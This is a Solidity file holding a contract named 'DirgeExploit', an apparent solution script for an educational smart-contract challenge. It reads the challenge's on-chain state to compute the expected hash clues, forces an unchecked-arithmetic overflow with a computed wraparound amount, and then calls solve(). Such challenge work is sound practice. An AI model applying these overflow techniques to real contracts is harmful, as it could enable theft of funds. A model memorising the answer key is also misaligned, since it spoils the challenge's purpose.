// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IChallenge {
    function register() external;
    function registerLearner() external returns (address learner);
    function initializeLearner() external returns (address learner, bytes32 seed);
    function solve() external returns (address learner, bool solved, bytes32 hash);
    function isSolved() external view returns (bool);
    function isRegistered(address learner) external view returns (bool);
    function isInitialized(address learner) external view returns (bool);
    function emberByLearner(address learner) external view returns (address);
    function chorusByLearner(address learner) external view returns (address);
    function oracleByLearner(address learner) external view returns (address);
}

interface IDirgeArithmetic {
    function learner() external view returns (address);
    function choir() external view returns (address);
    function conductor() external view returns (address);
    function counter() external view returns (uint256);
    function emberLoad() external view returns (uint256);
    function ashTurns() external view returns (uint256);
    function checkedCallCount() external view returns (uint256);
    function uncheckedCallCount() external view returns (uint256);
    function ashUsed() external view returns (bool);
    function ashCrestRaised() external view returns (bool);
    function emberCrowned() external view returns (bool);
    function emberLatch() external view returns (bytes32);
    function ashLatch() external view returns (bytes32);
    function choirNote() external view returns (bytes32);
    function hushLatch() external view returns (bytes32);
    function ashCrest() external view returns (bytes32);
    function stagedEmber() external view returns (uint256);
    function stagedAsh() external view returns (uint256);
    function emberGlyph() external view returns (bytes32);
    function ashGlyph() external view returns (bytes32);

    function hum(bytes32 salt) external;
    function laceEmber(uint256 amount, bytes32 memo) external;
    function laceAsh(uint256 amount, bytes32 memo) external;
    function ringEmber(bytes32 memo) external;
    function ringAsh(bytes32 memo) external;
    function crownEmber(bytes32 memo) external;
}

interface IDirgeRevert {
    function learner() external view returns (address);
    function meter() external view returns (address);
    function oracle() external view returns (address);
    function conductor() external view returns (address);
    function brassCode() external view returns (uint256);
    function heardBrass() external view returns (bool);
    function heardVelvet() external view returns (bool);
    function brassExact() external view returns (bool);
    function rawChorus() external view returns (bool);
    function typedChorus() external view returns (bool);
    function velvetPair() external view returns (bool);
    function versePair() external view returns (bool);
    function hushed() external view returns (bool);
    function brassNote() external view returns (bytes32);
    function velvetNote() external view returns (bytes32);
    function chorusNote() external view returns (bytes32);
    function scoreNote() external view returns (bytes32);
    function hushNote() external view returns (bytes32);
    function codaNote() external view returns (bytes32);

    function sipBrass(bytes32 clue) external;
    function sipVelvet(bytes32 clue) external;
    function braidStatic(bytes32 clue) external;
    function echoBrass(bytes32 clue) external;
    function echoVelvet(bytes32 clue) external;
    function weighVerse(uint256 input, bytes32 clue) external;
    function hushVerse(bytes32 clue) external;
}

contract DirgeExploit {
    bytes4 internal constant PANIC_SELECTOR = 0x4e487b71;
    bytes4 internal constant CUSTOM_SELECTOR = bytes4(keccak256("ExpectedCustom(uint256)"));
    uint256 internal constant PANIC_CODE = 0x11;
    uint256 internal constant CUSTOM_CODE = 1;
    uint256 internal constant EMBER_AMOUNT = 1;

    IChallenge public immutable challenge;
    address public immutable learner;

    constructor(address challenge_, address learner_) {
        challenge = IChallenge(challenge_);
        learner = learner_;
    }

    function execute() external {
        if (!challenge.isRegistered(learner)) {
            challenge.register();
        } else if (!challenge.isInitialized(learner)) {
            challenge.initializeLearner();
        }

        IDirgeArithmetic arithmetic = IDirgeArithmetic(challenge.emberByLearner(learner));
        IDirgeRevert revertModule = IDirgeRevert(challenge.chorusByLearner(learner));

        require(address(arithmetic) != address(0), "arithmetic missing");
        require(address(revertModule) != address(0), "revert missing");

        arithmetic.hum(keccak256("dirge-hum"));

        revertModule.sipBrass(_sipBrassClue(arithmetic));
        revertModule.sipVelvet(_sipVelvetClue(arithmetic));

        arithmetic.laceEmber(EMBER_AMOUNT, _laceEmberMemo(arithmetic, EMBER_AMOUNT));
        arithmetic.ringEmber(_ringEmberMemo(arithmetic));

        revertModule.braidStatic(_braidStaticClue(arithmetic, revertModule));

        uint256 ashAmount = type(uint256).max - arithmetic.counter() + 1;
        arithmetic.laceAsh(ashAmount, _laceAshMemo(arithmetic, ashAmount));
        arithmetic.ringAsh(_ringAshMemo(arithmetic));

        revertModule.echoBrass(_echoBrassClue(arithmetic, revertModule));
        revertModule.echoVelvet(_echoVelvetClue(arithmetic, revertModule));

        uint256 verseInput = arithmetic.emberLoad();
        revertModule.weighVerse(verseInput, _weighVerseClue(arithmetic, revertModule, verseInput));
        revertModule.hushVerse(_hushVerseClue(arithmetic, revertModule));

        arithmetic.crownEmber(_crownEmberMemo(arithmetic, revertModule));

        (, bool solved,) = challenge.solve();
        require(solved, "solve failed");
    }

    function _sipBrassClue(IDirgeArithmetic arithmetic) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                PANIC_SELECTOR,
                PANIC_CODE,
                arithmetic.choirNote(),
                address(this),
                challenge.oracleByLearner(learner),
                uint256(0x31)
            )
        );
    }

    function _sipVelvetClue(IDirgeArithmetic arithmetic) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                CUSTOM_SELECTOR,
                CUSTOM_CODE,
                arithmetic.choirNote(),
                address(this),
                challenge.oracleByLearner(learner),
                uint256(0x41)
            )
        );
    }

    function _laceEmberMemo(IDirgeArithmetic arithmetic, uint256 amount) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                arithmetic.emberLatch(),
                arithmetic.choirNote(),
                amount,
                address(this),
                uint256(0x11)
            )
        );
    }

    function _ringEmberMemo(IDirgeArithmetic arithmetic) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                arithmetic.emberGlyph(),
                arithmetic.stagedEmber(),
                arithmetic.checkedCallCount(),
                arithmetic.choirNote(),
                address(this),
                uint256(0x13)
            )
        );
    }

    function _braidStaticClue(
        IDirgeArithmetic arithmetic,
        IDirgeRevert revertModule
    ) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                revertModule.brassNote(),
                revertModule.velvetNote(),
                revertModule.brassCode(),
                arithmetic.emberLatch(),
                address(this),
                uint256(0x52)
            )
        );
    }

    function _laceAshMemo(IDirgeArithmetic arithmetic, uint256 amount) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                arithmetic.ashLatch(),
                arithmetic.choirNote(),
                amount,
                address(this),
                uint256(0x21)
            )
        );
    }

    function _ringAshMemo(IDirgeArithmetic arithmetic) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                arithmetic.ashGlyph(),
                arithmetic.stagedAsh(),
                arithmetic.uncheckedCallCount(),
                arithmetic.choirNote(),
                address(this),
                uint256(0x23)
            )
        );
    }

    function _echoBrassClue(
        IDirgeArithmetic arithmetic,
        IDirgeRevert revertModule
    ) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                revertModule.chorusNote(),
                PANIC_CODE,
                revertModule.brassNote(),
                arithmetic.ashLatch(),
                address(this),
                uint256(0x61)
            )
        );
    }

    function _echoVelvetClue(
        IDirgeArithmetic arithmetic,
        IDirgeRevert revertModule
    ) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                revertModule.chorusNote(),
                revertModule.velvetNote(),
                CUSTOM_SELECTOR,
                CUSTOM_CODE,
                arithmetic.choirNote(),
                address(this),
                uint256(0x63)
            )
        );
    }

    function _weighVerseClue(
        IDirgeArithmetic arithmetic,
        IDirgeRevert revertModule,
        uint256 input
    ) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                revertModule.hushNote(),
                input,
                input + 1,
                revertModule.scoreNote(),
                arithmetic.ashCrest(),
                address(this),
                uint256(0x74)
            )
        );
    }

    function _hushVerseClue(
        IDirgeArithmetic arithmetic,
        IDirgeRevert revertModule
    ) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                revertModule.codaNote(),
                revertModule.brassCode(),
                challenge.oracleByLearner(learner),
                arithmetic.hushLatch(),
                address(this),
                uint256(0x96)
            )
        );
    }

    function _crownEmberMemo(
        IDirgeArithmetic arithmetic,
        IDirgeRevert revertModule
    ) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                arithmetic.hushLatch(),
                arithmetic.emberLatch(),
                arithmetic.ashLatch(),
                arithmetic.choirNote(),
                arithmetic.ashCrest(),
                revertModule.codaNote(),
                address(this),
                uint256(0x33)
            )
        );
    }
}
